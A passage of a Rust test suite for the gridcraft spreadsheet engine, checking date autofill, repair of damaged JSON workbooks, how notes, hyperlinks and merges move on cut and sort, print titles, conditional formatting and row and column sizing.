    assert_eq!(v(&s, "A3"), ymd(2028, 3, 31));
    let s = series_date("1996-01-31", "A1:A3", "month");
    assert_eq!(v(&s, "A2"), ymd(1996, 2, 29));
}

#[test]
fn fill_series_year_clamps_leap_day() {
    let s = series_date("2028-02-29", "A1:A5", "year");
    assert_eq!(v(&s, "A2"), ymd(2029, 2, 28));
    assert_eq!(v(&s, "A5"), ymd(2032, 2, 29));
}

#[test]
fn autofill_month_pattern_uses_workbook_date_system() {
    use std::sync::Arc;

    use gridcraft_core::date::serial_from_ymd;
    use gridcraft_core::{DateSystem, RangeRef};

    for sys in [DateSystem::D1900, DateSystem::D1904] {
        for (source, target, seeds, expected) in [
            ("A1:A2", "A1:A6", ["2026-01-31", "2026-03-31"], ["2026-01-31", "2026-03-31", "2026-05-31", "2026-07-31", "2026-09-30", "2026-11-30"]),
            ("A5:A6", "A1:A6", ["2026-09-30", "2026-11-30"], ["2026-01-30", "2026-03-30", "2026-05-30", "2026-07-30", "2026-09-30", "2026-11-30"]),
        ] {
            let mut s = s();
            Arc::make_mut(&mut s.doc_mut().unwrap().wb).date_system = sys;
            let start = RangeRef::parse(source).unwrap().start.a1();
            s.execute("range.setValues", json!({"range": start, "values": [[seeds[0]], [seeds[1]]]})).unwrap();
            s.execute("edit.autoFill", json!({"source": source, "target": target})).unwrap();
            for (row, date) in expected.iter().enumerate() {
                let parts: Vec<i64> = date.split('-').map(|p| p.parse().unwrap()).collect();
                let expected = Value::Number(serial_from_ymd(sys, parts[0], parts[1], parts[2]).unwrap());
                let cell = CellRef::new(row as u32, 0).a1();
                assert_eq!(v(&s, &cell), expected, "{sys:?} {source} -> {target}, {cell}: {date}");
            }
        }
    }
}

#[test]
fn autofill_month_pattern_clamps_to_month_end() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["2026-01-31"], ["2026-03-31"]]})).unwrap();
    s.execute("edit.autoFill", json!({"source": "A1:A2", "target": "A1:A6"})).unwrap();
    assert_eq!(v(&s, "A3"), ymd(2026, 5, 31));
    assert_eq!(v(&s, "A4"), ymd(2026, 7, 31));
    assert_eq!(v(&s, "A5"), ymd(2026, 9, 30));
    assert_eq!(v(&s, "A6"), ymd(2026, 11, 30));
}

#[test]
fn json_import_rebuilds_cell_store_bands_and_counts() {
    // #1008: the JSON reader trusted serialized band keys and the cached length. A file written
    // with a cell in the wrong band lost it from lookup, and a forged count underflowed on the
    // next removal.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A5", "input": "keep"})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let mut v: serde_json::Value = serde_json::to_value(&**wb).unwrap();
    {
        let cells = v["sheets"][0]["cells"].as_object_mut().unwrap();
        let bands = cells["bands"].as_object_mut().unwrap();
        let band = bands.remove("0").expect("the cell is in band 0");
        let cell = band["rows"]["4"]["0"].clone();
        // Off-grid rows never belong in a sheet, whatever band holds them.
        bands.insert("1".into(), band);
        bands.insert("16384".into(), json!({"rows": {"1048576": {"0": cell}}}));
        cells.insert("len".into(), json!(0));
    }
    let bytes = serde_json::to_vec(&v).unwrap();
    let (back, warnings) = crate::io::open_bytes("book.json", &bytes).unwrap();
    let sh = back.active().unwrap();
    let cell = sh.cell(CellRef::parse("A5").unwrap());
    assert_eq!(cell.map(|c| c.value.clone()), Some(Value::text("keep")), "the cell is found where its row says");
    assert_eq!(sh.cells.len(), 1, "the count is rebuilt from the cells");
    assert!(warnings.iter().any(|w| w.contains("outside the 1,048,576")), "{warnings:?}");
    // Removal stays consistent: the forged count used to underflow.
    let mut cells = sh.cells.clone();
    cells.remove(CellRef::parse("A5").unwrap());
    assert_eq!(cells.len(), 0);
}

#[test]
fn json_import_orders_ranges_and_repairs_arrays() {
    // #2160: ranges and arrays were taken from a JSON workbook as written. A merge with its
    // corners swapped (or off the sheet) wrapped `height()` to about 4.29e9 in release, and an
    // array shorter than rows x cols was indexed past its end. Like Excel with a damaged file,
    // the open goes on: ranges are put in order on the sheet, damaged values are dropped.
    let mut s = s();
    s.execute("home.mergeCells", json!({"range": "B2:C3"})).unwrap();
    s.execute("cell.set", json!({"cell": "A5", "input": "keep"})).unwrap();
    s.execute("cell.set", json!({"cell": "B5", "input": "=LEN(A5)"})).unwrap();
    s.execute("cell.set", json!({"cell": "C5", "input": "7"})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let good: serde_json::Value = serde_json::to_value(&**wb).unwrap();

    let mut file = good.clone();
    file["sheets"][0]["merges"][0] = json!({"start": {"row": 4_000_000_000u32, "col": 5}, "end": {"row": 2, "col": 1}});
    let (back, _) = crate::io::open_bytes("book.json", &serde_json::to_vec(&file).unwrap()).unwrap();
    let merge = back.active().unwrap().merges[0];
    assert_eq!(merge, gridcraft_core::RangeRef::parse("B3:F1048576").unwrap());
    assert_eq!(merge.height(), 1_048_574);

    // B5 (a formula) caches an array that claims a million values and holds none; C5 (a
    // constant) holds a well-formed array with a damaged one nested in it.
    let mut file = good;
    let band = file["sheets"][0]["cells"]["bands"].as_object_mut().unwrap().values_mut().next().unwrap();
    band["rows"]["4"]["1"]["value"] = json!({"t": "Array", "v": {"rows": 1000, "cols": 1000, "data": []}});
    let nested = json!({"t": "Array", "v": {"rows": 2, "cols": 2, "data": [{"t": "Number", "v": 1.0}]}});
    band["rows"]["4"]["2"]["value"] = json!({"t": "Array", "v": {"rows": 1, "cols": 2, "data": [{"t": "Number", "v": 1.0}, nested]}});
    let bytes = serde_json::to_vec(&file).unwrap();
    let (back, warnings) = crate::io::open_bytes("book.json", &bytes).unwrap();
    let sh = back.active().unwrap();
    let value = |a: &str| sh.cell(CellRef::parse(a).unwrap()).map(|c| c.value.clone());
    assert_eq!(value("B5"), Some(Value::Empty), "the damaged cached result is dropped");
    assert_eq!(value("C5"), Some(Value::Empty), "a damaged array nested in another is found");
    assert_eq!(value("A5"), Some(Value::text("keep")), "the rest of the sheet loads");
    assert!(sh.cell(CellRef::parse("B5").unwrap()).unwrap().formula.is_some(), "the formula stays");
    assert_eq!(
        warnings.iter().filter(|w| w.contains("was damaged")).collect::<Vec<_>>(),
        [&"The value saved in Sheet1!B5 (and 1 more) was damaged, so it was dropped; the cells with a formula calculate theirs again.".to_string()]
    );

    // Opened in the session, the formula calculates its value again.
    s.execute("file.open", json!({"name": "book.json", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    assert_eq!(v(&s, "B5"), Value::Number(4.0));
    assert_eq!(v(&s, "C5"), Value::Empty);
}

#[test]
fn notes_comments_and_links_survive_a_json_save() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
    s.execute("review.newNote", json!({"cell": "A1", "text": "note", "author": "Example"})).unwrap();
    s.execute("review.newComment", json!({"cell": "B2", "text": "comment", "author": "Example"})).unwrap();
    s.execute("insert.link", json!({"cell": "C3", "target": "Sheet1!A1", "tooltip": "jump"})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let bytes = crate::io::save_bytes(wb, "book.json").unwrap();
    let (back, _) = crate::io::open_bytes("book.json", &bytes).unwrap();
    let (before, after) = (wb.active().unwrap(), back.active().unwrap());
    assert_eq!((before.comments.len(), before.hyperlinks.len()), (2, 1));
    assert_eq!(after.comments, before.comments);
    assert_eq!(after.hyperlinks, before.hyperlinks);
    assert_eq!(after.cells, before.cells);
}

/// Writing a note or a comment on a cell that has one of the same kind edits its text: the
/// replies, the resolved state, the dates and the note's box stay. `comment` replaced the whole
/// thread, so editing a comment dropped its replies.
#[test]
fn editing_a_note_or_a_comment_keeps_its_thread() {
    let mut s = s();
    s.execute("review.newComment", json!({"cell": "B2", "text": "first", "author": "Ada"})).unwrap();
    s.execute("review.replyComment", json!({"cell": "B2", "text": "reply", "author": "Bob"})).unwrap();
    s.execute("review.resolveComment", json!({"cell": "B2", "resolved": true})).unwrap();
    s.execute("review.newComment", json!({"cell": "B2", "text": "edited"})).unwrap();
    s.execute("review.newNote", json!({"cell": "A1", "text": "note", "author": "Ada"})).unwrap();
    s.execute("review.showNote", json!({"cell": "A1"})).unwrap();
    s.execute("review.newNote", json!({"cell": "A1", "text": "changed"})).unwrap();
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    let thread = &sh.comments[&CellRef::parse("B2").unwrap()];
    assert_eq!((thread.author.as_str(), thread.text.as_str()), ("Ada", "edited"));
    assert_eq!(thread.replies, vec![("Bob".to_string(), "reply".to_string())]);
    assert!(thread.resolved && thread.threaded);
    let note = &sh.comments[&CellRef::parse("A1").unwrap()];
    assert_eq!((note.author.as_str(), note.text.as_str()), ("Ada", "changed"));
    assert!(note.visible && !note.threaded);
    // A note written over a comment replaces it.
    s.execute("review.newNote", json!({"cell": "B2", "text": "plain"})).unwrap();
    let d = s.doc().unwrap();
    let replaced = &d.wb.active().unwrap().comments[&CellRef::parse("B2").unwrap()];
    assert!(!replaced.threaded && replaced.replies.is_empty());
}

/// A cut moves the block's notes, hyperlinks and merged areas with it. The source's cells and
/// pictures were removed but the block's merges and notes were not, so one merged block became
/// two (an empty one left at the old place) and a note ended up on both the old and the new
/// cell. Hyperlinks were not transferred at all.
#[test]
fn a_cut_moves_the_sources_notes_hyperlinks_and_merges() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "y"})).unwrap();
    s.execute("review.newNote", json!({"cell": "A1", "text": "note", "author": "Example"})).unwrap();
    s.execute("insert.link", json!({"cell": "A1", "target": "https://example.com"})).unwrap();
    s.execute("home.mergeCells", json!({"range": "A1:B1"})).unwrap();

    s.execute("edit.cut", json!({"range": "A1:B1"})).unwrap();
    s.execute("edit.paste", json!({"at": "D1"})).unwrap();

    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    let (a1, d1) = (CellRef::parse("A1").unwrap(), CellRef::parse("D1").unwrap());
    assert_eq!(sh.merges, vec![gridcraft_core::RangeRef::parse("D1:E1").unwrap()], "the old merge must not stay behind");
    assert!(!sh.comments.contains_key(&a1), "the note moved");
    assert!(sh.comments.contains_key(&d1), "the note is at the new cell");
    assert!(!sh.hyperlinks.contains_key(&a1), "the hyperlink moved");
    assert!(sh.hyperlinks.contains_key(&d1), "the hyperlink is at the new cell");
    // The cells themselves moved as before; E1 is covered by the pasted merge (merging
    // A1:B1 cleared B1, so only the anchor's content travels).
    assert_eq!(v(&s, "D1"), Value::text("x"));
    assert!(v(&s, "A1").is_empty() && v(&s, "B1").is_empty());
}

/// A cell that holds only a hyperlink (its content cleared) is still part of the block: a
/// cut must carry the link to the destination instead of dropping it with the source.
#[test]
fn a_cut_carries_a_link_only_cell() {
    let mut s = s();
    s.execute("insert.link", json!({"cell": "A1", "target": "https://example.com"})).unwrap();
    let a1 = CellRef::parse("A1").unwrap();
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sh.remove_cell(a1);
    assert!(sh.cell(a1).is_none(), "A1 holds only the link");
    s.execute("edit.cut", json!({"range": "A1:B1"})).unwrap();
    s.execute("edit.paste", json!({"at": "D1"})).unwrap();

    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert!(!sh.hyperlinks.contains_key(&CellRef::parse("A1").unwrap()), "the link left the source");
    assert!(sh.hyperlinks.contains_key(&CellRef::parse("D1").unwrap()), "the link arrived at the destination");
}

/// Page Layout ▸ Print Titles: naming one axis must not clear the other. `print_titles` read
/// both `rows` and `cols` into `Option`s and assigned both unconditionally, so
/// `{"rows":"2:2"}` silently dropped the repeated columns from every printed page.
#[test]
fn print_titles_keeps_the_axis_it_is_not_given() {
    let mut s = s();
    s.execute("pageLayout.printTitles", json!({"rows": "1:1", "cols": "A:A"})).unwrap();
    let titles = |s: &Session| {
        let d = s.doc().unwrap();
        let sh = d.wb.active().unwrap();
        (sh.print.title_rows, sh.print.title_cols)
    };
    assert_eq!(titles(&s), (Some((0, 0)), Some((0, 0))));
    // Only rows: the columns stay.
    s.execute("pageLayout.printTitles", json!({"rows": "2:2"})).unwrap();
    assert_eq!(titles(&s), (Some((1, 1)), Some((0, 0))), "rows alone must not clear the columns");
    // Only columns: the rows stay.
    s.execute("pageLayout.printTitles", json!({"cols": "B:B"})).unwrap();
    assert_eq!(titles(&s), (Some((1, 1)), Some((1, 1))), "columns alone must not clear the rows");
    // An empty value clears that axis on purpose.
    s.execute("pageLayout.printTitles", json!({"cols": ""})).unwrap();
    assert_eq!(titles(&s), (Some((1, 1)), None));
    // A bad range is an error, not a silent wipe.
    assert!(s.execute("pageLayout.printTitles", json!({"rows": "not a range"})).is_err());
    assert_eq!(titles(&s), (Some((1, 1)), None));
}

/// Sorting and removing duplicates rewrite the rows of a range. The cells, pictures, row heights
/// and anchors travel with them, but the notes and hyperlinks hung off their old cells: a note
/// describing one record ended up annotating whatever landed on that row, and on a removed row it
/// annotated blank cells.
#[test]
fn sort_and_remove_duplicates_move_the_rows_notes_and_links() {
    fn setup(values: [&str; 5]) -> Session {
        let mut s = s();
        for (row, text) in values.iter().enumerate() {
            s.execute("cell.set", json!({"cell": format!("A{}", row + 1), "input": text})).unwrap();
        }
        s.execute("review.newNote", json!({"cell": "B5", "text": "late", "author": "Example"})).unwrap();
        s.execute("insert.link", json!({"cell": "B4", "target": "https://example.com/4"})).unwrap();
        s
    }
    let notes_and_links = |s: &Session| {
        let sh = s.doc().unwrap().wb.active().unwrap().clone();
        let cells = ["B2", "B3", "B4", "B5"].map(|c| CellRef::parse(c).unwrap());
        (cells.map(|c| sh.comments.get(&c).map(|m| m.text.clone())), cells.map(|c| sh.hyperlinks.get(&c).map(|h| h.target.clone())))
    };

    // Sort ascending with unique keys d,a,e,b,c: the order becomes a(2), b(4), c(5), d(1), e(3).
    // The note on B5 describes row 5's record ("c"), which lands on row 3; the link on B4
    // describes row 4's record ("b"), which lands on row 2. Both must travel with their record.
    let mut s = setup(["d", "a", "e", "b", "c"]);
    s.execute("data.sort", json!({"range": "A1:B5", "keys": [{"column": "A"}]})).unwrap();
    assert_eq!(v(&s, "A3"), Value::text("c"));
    assert_eq!(v(&s, "A5"), Value::text("e"));
    let (notes, links) = notes_and_links(&s);
    assert_eq!(notes[1], Some("late".to_string()), "the note moved with its record: {notes:?}");
    assert_eq!(links[0], Some("https://example.com/4".to_string()), "the link moved with its record: {links:?}");

    // Remove duplicates keeps the first of each value: rows 3 and 5 go, and row 4's record moves
    // to row 3. The note on B5 described row 5 and goes with it.
    let mut s = setup(["a", "b", "a", "c", "a"]);
    s.execute("data.removeDuplicates", json!({"range": "A1:B5"})).unwrap();
    assert_eq!(v(&s, "A3"), Value::text("c"));
    let (notes, _) = notes_and_links(&s);
    assert!(notes.iter().all(Option::is_none), "a note on a removed row goes with it: {notes:?}");
}

/// Insert › Link sorts a target as Excel's dialog does: a sheet reference, a defined name or `#…` is
/// a place in this document, anything else an existing file or web page. A file saved as a
/// `location` opens nothing in Excel (#800).
#[test]
fn links_to_files_are_saved_as_external_relationships() {
    use std::io::Read;
    let mut s = s();
    s.execute("formulas.defineName", json!({"name": "Price", "refersTo": "=Sheet1!$A$1"})).unwrap();
    s.execute("insert.table", json!({"range": "F1:G3", "name": "Sales"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Q#1"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    let links = [
        ("A1", "Source.xlsx", true),
        ("A2", r"C:\Temp\Book.xlsx", true),
        ("A3", r"..\Reports\Q1.xlsx", true),
        ("A4", "Other.xlsx#Sheet1!A2", true),
        ("A5", "https://example.com/a.xlsx", true),
        ("A6", "Sheet1!B2", false),
        ("A7", "#Sheet1!B3", false),
        ("A8", "Price", false),
        ("A9", "'Sheet1'!C4:D5", false),
        ("A10", "Sales", false),
        ("A11", "'Q#1'!B2", false),
    ];
    for (cell, target, _) in links {
        s.execute("insert.link", json!({"cell": cell, "target": target})).unwrap();
    }
    let bytes = gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap();
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(bytes.clone())).unwrap();
    let mut part = |name: &str| {
        let mut text = String::new();
        zip.by_name(name).unwrap().read_to_string(&mut text).unwrap();
        text
    };
    let (sheet, rels) = (part("xl/worksheets/sheet1.xml"), part("xl/worksheets/_rels/sheet1.xml.rels"));
    for (cell, target, external) in links {
        let file = target.split_once('#').map_or(target, |(f, _)| f);
        let as_rel = format!("Target=\"{file}\" TargetMode=\"External\"");
        let as_location = format!("location=\"{}\"", target.trim_start_matches('#'));
        assert_eq!(rels.contains(&as_rel), external, "{cell} {target}: {rels}");
        assert_eq!(sheet.contains(&as_location), !external, "{cell} {target}: {sheet}");
    }
    assert!(sheet.contains("location=\"Sheet1!A2\""), "{sheet}");
    let (back, _) = gridcraft_xlsx::read_xlsx(&bytes).unwrap();
    for (cell, target, external) in links {
        let h = &back.sheet(0).unwrap().hyperlinks[&CellRef::parse(cell).unwrap()];
        assert_eq!((h.target.as_str(), h.external), (target.trim_start_matches('#'), external), "{cell}");
    }
}

#[test]
fn evaluate_formula_steps_snap_only_the_root() {
    // Excel snaps a near-cancelling subtraction only at the root of a formula, so an inner step shows
    // the IEEE residue while the final result of =(A1-B1) is the same residue, and =A1-B1 shows 0 for both.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1.0, 1.0 + f64::EPSILON]]})).unwrap();
    let steps = |s: &mut Session, f: &str| s.execute("formulas.evaluateFormula", json!({"formula": f})).unwrap();
    let find = |r: &serde_json::Value, expr: &str| {
        r["steps"].as_array().unwrap().iter().find(|x| x["expression"] == expr).map(|x| x["value"].as_f64().unwrap())
    };

    let r = steps(&mut s, "=(A1-B1)");
    assert_eq!(find(&r, "A1-B1"), Some(-f64::EPSILON));
    assert_eq!(r["result"].as_f64(), Some(-f64::EPSILON));

    let r = steps(&mut s, "=A1-B1");
    assert_eq!(find(&r, "A1-B1"), Some(0.0), "the root step is the result");
    assert_eq!(r["result"].as_f64(), Some(0.0));

    // An inner step of a larger formula does not snap, even when it is itself a subtraction.
    let r = steps(&mut s, "=A1-B1+0");
    assert_eq!(find(&r, "A1-B1"), Some(-f64::EPSILON));
    assert_eq!(r["result"].as_f64(), Some(-f64::EPSILON));
}

#[test]
fn vertical_alignment_commands_and_roundtrip() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "top"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "middle"})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "bottom"})).unwrap();

    s.execute("selection.set", json!({"range": "A1"})).unwrap();
    s.execute("home.alignTop", json!({})).unwrap();

    s.execute("selection.set", json!({"range": "A2"})).unwrap();
    s.execute("home.alignMiddle", json!({})).unwrap();

    s.execute("selection.set", json!({"range": "A3"})).unwrap();
    s.execute("home.alignBottom", json!({})).unwrap();

    let style_of = |s: &Session, cell: &str| {
        let d = s.doc().unwrap();
        d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse(cell).unwrap())).clone()
    };

    assert_eq!(style_of(&s, "A1").align.v, gridcraft_model::VAlign::Top);
    assert_eq!(style_of(&s, "A2").align.v, gridcraft_model::VAlign::Center);
    assert_eq!(style_of(&s, "A3").align.v, gridcraft_model::VAlign::Bottom);

    let d = s.doc().unwrap();
    let bytes = gridcraft_xlsx::write_xlsx(&d.wb).unwrap();
    let (reopened, _) = gridcraft_xlsx::read_xlsx(&bytes).unwrap();
    let reopen_style = |cell: &str| reopened.styles.get(reopened.active().unwrap().style_id(CellRef::parse(cell).unwrap())).clone();
    assert_eq!(reopen_style("A1").align.v, gridcraft_model::VAlign::Top);
    assert_eq!(reopen_style("A2").align.v, gridcraft_model::VAlign::Center);
    assert_eq!(reopen_style("A3").align.v, gridcraft_model::VAlign::Bottom);
}

/// Icon-set thresholds as read from a file (one per icon, the first the lower bound) decide the
/// icon; a rule without thresholds uses Excel's defaults (percent 33 and 67) (#235).
#[test]
fn icon_set_thresholds_from_files_pick_the_icon() {
    use gridcraft_model::{CfRule, CfValueKind, CondFormat};
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[0], [10], [20], [30], [100]]})).unwrap();
    s.execute("home.conditionalFormat", json!({"range": "A1:A5", "rule": {"type": "iconSet", "set": "3Arrows"}})).unwrap();
    let icon = |s: &Session, a: &str| {
        let wb = &s.doc().unwrap().wb;
        crate::cf::CfCache::new().look(wb, 0, CellRef::parse(a).unwrap()).and_then(|l| l.icon).map(|(_, i)| i)
    };
    // Defaults: percent of the 0..100 span, so 30 is still the lowest icon.
    assert_eq!([icon(&s, "A1"), icon(&s, "A4"), icon(&s, "A5")], [Some(0), Some(0), Some(2)]);
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sh.cond_formats = vec![CondFormat {
        ranges: vec![gridcraft_core::RangeRef::parse("A1:A5").unwrap()],
        rule: CfRule::IconSet {
            set: "3Arrows".into(),
            thresholds: vec![CfValueKind::Percent(0.0), CfValueKind::Number(10.0), CfValueKind::Number(25.0)],
            reverse: false,
            show_value: true,
        },
        priority: 1,
        stop_if_true: false,
    }];
    assert_eq!([icon(&s, "A1"), icon(&s, "A2"), icon(&s, "A3"), icon(&s, "A4")], [Some(0), Some(1), Some(1), Some(2)]);
}

/// `home.conditionalFormat` styles take colours the way the other formatting commands do, refuse
/// keys they would drop, and keep a text criterion already written as a string literal.
#[test]
fn conditional_format_styles_take_hex_colours_and_quoted_values() {
    use gridcraft_model::{CfRule, Color, Fill};
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Open"], ["Closed"], ["Blocked"]]})).unwrap();
    let rule = |s: &Session, i: usize| s.doc().unwrap().wb.active().unwrap().cond_formats[i].rule.clone();
    let style = |r: &CfRule| match r {
        CfRule::Expression { style, .. } | CfRule::CellIs { style, .. } => (**style).clone(),
        other => panic!("{other:?}"),
    };
    s.execute(
        "home.conditionalFormat",
        json!({"range": "A1:A3", "rule": {"type": "expression", "formula": "=A1=\"Open\"", "style": {"fill": "#FFF2CC", "font": {"bold": true, "color": "#9C0006"}}}}),
    )
    .unwrap();
    let st = style(&rule(&s, 0));
    assert_eq!(st.fill, Fill::solid(Color::Rgb(0xFFF2CC)));
    assert_eq!((st.font.bold, st.font.color), (true, Color::Rgb(0x9C0006)));
    // A fill colour without a pattern is solid; the model's own shape still works.
    s.execute(
        "home.conditionalFormat",
        json!({"range": "A1", "rule": {"type": "expression", "formula": "=TRUE", "style": {"fill": {"fg": "C6EFCE"}}}}),
    )
    .unwrap();
    assert_eq!(style(&rule(&s, 0)).fill, Fill::solid(Color::Rgb(0xC6EFCE)));
    let internal = json!({"fill": {"pattern": "Solid", "fg": {"Rgb": 16773836}}, "borders": {"left": {"style": "Thin", "color": "#C00000"}}});
    s.execute("home.conditionalFormat", json!({"range": "A1", "rule": {"type": "expression", "formula": "=TRUE", "style": internal}})).unwrap();
    let st = style(&rule(&s, 0));
    assert_eq!((st.fill.fg, st.borders.left.color), (Color::Rgb(0xFFF2CC), Color::Rgb(0xC00000)));
    // `"none"` is no fill (the format only sets the font), as `home.fillColor` reads it.
    s.execute(
        "home.conditionalFormat",
        json!({"range": "A1", "rule": {"type": "expression", "formula": "=TRUE", "style": {"fill": "none", "font": {"bold": true}}}}),
    )
    .unwrap();
    let st = style(&rule(&s, 0));
    assert_eq!((st.fill, st.font.bold), (Fill::default(), true));
    // Keys that would be dropped, leaving a rule that shows nothing, are refused.
    let n = s.doc().unwrap().wb.active().unwrap().cond_formats.len();
    for bad in [json!({"preset": "greenFill"}), json!({"fillColor": "#FFF2CC"}), json!({"fill": "#nothex"}), json!("bold")] {
        let e = s.execute("home.conditionalFormat", json!({"range": "A1", "rule": {"type": "expression", "formula": "=TRUE", "style": bad}}));
        assert!(e.is_err(), "{bad} should be refused");
    }
    assert_eq!(s.doc().unwrap().wb.active().unwrap().cond_formats.len(), n);

    // `"Closed"` (a string literal, as in the file) and `Closed` both match the text Closed.
    for value in ["\"Closed\"", "Closed"] {
        s.execute(
            "home.conditionalFormat",
            json!({"range": "A1:A3", "rule": {"type": "cellIs", "operator": "equal", "value": value, "preset": "greenFill"}}),
        )
        .unwrap();
        assert!(matches!(rule(&s, 0), CfRule::CellIs { ref a, .. } if a == "\"Closed\""), "{value}");
        let wb = s.doc().unwrap().wb.clone();
        let mut cache = crate::cf::CfCache::new();
        let mut fill = |c: &str| cache.look(&wb, 0, CellRef::parse(c).unwrap()).and_then(|l| l.style).map(|st| st.fill.fg);
        assert_eq!(fill("A2"), Some(Color::Rgb(0xC6EFCE)), "{value}");
        s.execute("edit.undo", json!({})).unwrap();
    }
    // Text with quotes inside that isn't one literal is still quoted as text.
    s.execute("home.conditionalFormat", json!({"range": "A1", "rule": {"type": "cellIs", "operator": "equal", "value": "say \"hi\""}})).unwrap();
    assert!(matches!(rule(&s, 0), CfRule::CellIs { ref a, .. } if a == "\"say \"\"hi\"\"\""));
}

#[test]
fn row_height_and_column_width_take_a_list_of_areas() {
    // Issue #341: header drags on a multi-area selection size every selected line in one step.
    let mut s = s();
    s.execute("home.columnWidth", json!({"cols": "B:B,D:E", "width": 120})).unwrap();
    s.execute("home.rowHeight", json!({"rows": "2:2,4:5", "height": 40})).unwrap();
    let widths: Vec<f32> = (0..6).map(|c| s.doc().unwrap().wb.active().unwrap().col_width(c)).collect();
    let heights: Vec<f32> = (0..6).map(|r| s.doc().unwrap().wb.active().unwrap().row_height(r)).collect();
    for c in [1, 3, 4] {
        assert_eq!(widths[c], 120.0, "column {c}");
    }
    for c in [0, 2, 5] {
        assert_ne!(widths[c], 120.0, "column {c}");
    }
    for r in [1, 3, 4] {
        assert_eq!(heights[r], 40.0, "row {r}");
    }
    for r in [0, 2, 5] {
        assert_ne!(heights[r], 40.0, "row {r}");
    }
    assert!(s.execute("home.columnWidth", json!({"cols": "B:B,nope", "width": 50})).is_err());
    assert_eq!(s.doc().unwrap().wb.active().unwrap().col_width(1), 120.0, "a bad list changes nothing");
}

/// Programmatic callers lay out a sheet that isn't the active one: `sheet` (or a `Sheet!` prefix on
/// `rows`, `cols` or `cell`) picks it, instead of being ignored in favour of the active sheet.
#[test]
fn line_sizes_and_freeze_panes_take_a_sheet() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Data"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let sheet = |s: &Session, i: usize| s.doc().unwrap().wb.sheets[i].clone();
    let before = sheet(&s, 0);

    s.execute("view.freezePanes", json!({"sheet": "Data", "cell": "A2"})).unwrap();
    s.execute("home.columnWidth", json!({"sheet": "Data", "cols": "A:A", "width": 150})).unwrap();
    s.execute("home.columnWidth", json!({"cols": "Data!B:B,D:D", "chars": 20})).unwrap();
    // A null `sheet` is no `sheet`, as everywhere else: the prefix decides.
    s.execute("home.columnWidth", json!({"sheet": null, "cols": "Data!C:C", "chars": 20})).unwrap();
    s.execute("home.rowHeight", json!({"sheet": 1, "rows": "1:1", "height": 40})).unwrap();
    s.execute("home.hideColumns", json!({"sheet": "Data", "cols": "E:E"})).unwrap();
    s.execute("home.defaultWidth", json!({"sheet": "Data", "width": 80})).unwrap();
    let data = sheet(&s, 1);
    assert_eq!(data.freeze, Some((1, 0)));
    assert_eq!((data.col_width(0), data.col_width(1), data.col_width(2), data.col_width(3)), (150.0, 145.0, 145.0, 145.0));
    assert_eq!(data.row_height(0), 40.0);
    assert!(data.cols.get(&4).is_some_and(|c| c.hidden));
    assert_eq!(data.default_col_width, 80.0);
    assert_eq!(sheet(&s, 0), before, "the active sheet is untouched");
    assert_eq!(s.doc().unwrap().wb.active_sheet(), 0);

    s.execute("view.freezePanes", json!({"cell": "Data!B3"})).unwrap();
    assert_eq!(sheet(&s, 1).freeze, Some((2, 1)));
    s.execute("view.unfreezePanes", json!({"sheet": "Data"})).unwrap();
    s.execute("view.freezeTopRow", json!({"sheet": "Data"})).unwrap();
    assert_eq!(sheet(&s, 1).freeze, Some((1, 0)));

    // The selection belongs to the active sheet: another sheet needs explicit lines or a cell, and
    // a prefix can't contradict `sheet`.
    assert!(s.execute("home.columnWidth", json!({"sheet": "Data", "width": 10})).is_err());
    s.execute("view.unfreezePanes", json!({"sheet": "Data"})).unwrap();
    assert!(s.execute("view.freezePanes", json!({"sheet": "Data"})).is_err());
    assert!(s.execute("home.columnWidth", json!({"sheet": "Sheet1", "cols": "Data!B:B", "width": 10})).is_err());
    assert!(s.execute("home.rowHeight", json!({"rows": "Nope!1:1", "height": 10})).is_err());
    assert_eq!(sheet(&s, 0), before);
}

#[test]
fn mac_resize_replaces_saved_xlsx_dimensions() {
    use gridcraft_model::{Geometry, LineInfo};
    let mut s = s();
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sh.geometry = Geometry::Mac { digit_pt: 6 };
    sh.cols.insert(0, LineInfo { size: Some(64.0), saved_size: Some(8.0), saved_col_flags: Some((true, true)), ..Default::default() });
    sh.rows.insert(0, LineInfo { saved_size: Some(60.0), ..Default::default() });

    s.execute("home.columnWidth", json!({"cols": "A:A", "chars": 8.43})).unwrap();
    s.execute("home.rowHeight", json!({"rows": "1:1", "points": 15.51})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    // W3: the nearest representable width to 8.43 chars is 56 pt at d = 6.
    assert_eq!(sh.geometry.width_chars(f64::from(sh.col_width(0))), 8.5);
    assert_eq!((sh.cols[&0].saved_size, sh.cols[&0].saved_col_flags), (None, None));
    // H1: lay out at 15 points but save the new input height, not the old value or the floor.
    assert_eq!(sh.row_height(0), 20.0);
